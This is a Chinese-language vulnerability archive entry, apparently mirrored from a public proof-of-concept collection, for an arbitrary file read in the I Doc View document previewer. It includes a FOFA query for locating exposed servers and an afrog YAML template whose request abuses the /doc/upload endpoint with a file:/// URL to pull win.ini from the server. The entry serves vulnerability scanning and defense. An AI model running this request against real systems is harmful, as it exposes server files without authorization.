---
title: 'idocview-fileread: I Doc View任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: I Doc View
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-fileread.yaml
biupoc_url: https://poc.biu.life/ti/hxqAV5_EWUpRSKFQHujPKQ9MoLqE71NUzVRFydZJD-_KZ_4Lh0eRJC83BKDr5QO80zH7rHWJuear_aWDW0c41y-8zMCgfXYSuPEqq0S2
references:
- https://blog.csdn.net/LongL_GuYu/article/details/140048331
- https://github.com/anfugui/11111/blob/main/iDocView%20upload%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://juejin.cn/post/7317854227748290560
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://cn-sec.com/archives/3743573.html
- https://www.ddpoc.com/DVB-2023-5750.html
- https://buaq.net/go-206554.html
- https://cloud.tencent.com/developer/article/2376094
- https://www.secrss.com/articles/60990?app=1
- https://cn-sec.com/archives/2234185.html
- https://www.ddpoc.com/DVB-2024-5853.html
- https://dev.to/sharon_42e16b8da44dabde6d/idocview-rce-vulnerability-how-a-simple-url-leads-to-remote-code-execution-1ccc
---

# idocview-fileread: I Doc View任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hxqAV5_EWUpRSKFQHujPKQ9MoLqE71NUzVRFydZJD-_KZ_4Lh0eRJC83BKDr5QO80zH7rHWJuear_aWDW0c41y-8zMCgfXYSuPEqq0S2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：I Doc View
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title=="在线文档预览 - I Doc View"

## PoC

```yaml
id: idocview-fileread

info:
  name: I Doc View任意文件读取漏洞
  author: Wen
  severity: high
  verified: true
  description: |-
    fofa: title=="在线文档预览 - I Doc View"
  tags: idocview,fileread
  created: 2023/12/27

rules:
  r0:
    request:
      method: GET
      path: /doc/upload?token=testtoken&url=file:///C:/windows/win.ini&name=test.txt
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"srcUrl":')  && 
      response.body.bcontains(b'"/data/test/') &&
      response.body.bcontains(b'"ext":')
expression: r0()
```

独立文件：[`pocs/2025/2025_idocview-fileread-i-doc-view任意文件读取漏洞.yaml`](../../pocs/2025/2025_idocview-fileread-i-doc-view任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-fileread.yaml
- https://blog.csdn.net/LongL_GuYu/article/details/140048331
- https://github.com/anfugui/11111/blob/main/iDocView%20upload%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://juejin.cn/post/7317854227748290560
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://cn-sec.com/archives/3743573.html
- https://www.ddpoc.com/DVB-2023-5750.html
- https://buaq.net/go-206554.html
- https://cloud.tencent.com/developer/article/2376094
- https://www.secrss.com/articles/60990?app=1
- https://cn-sec.com/archives/2234185.html
- https://www.ddpoc.com/DVB-2024-5853.html
- https://dev.to/sharon_42e16b8da44dabde6d/idocview-rce-vulnerability-how-a-simple-url-leads-to-remote-code-execution-1ccc
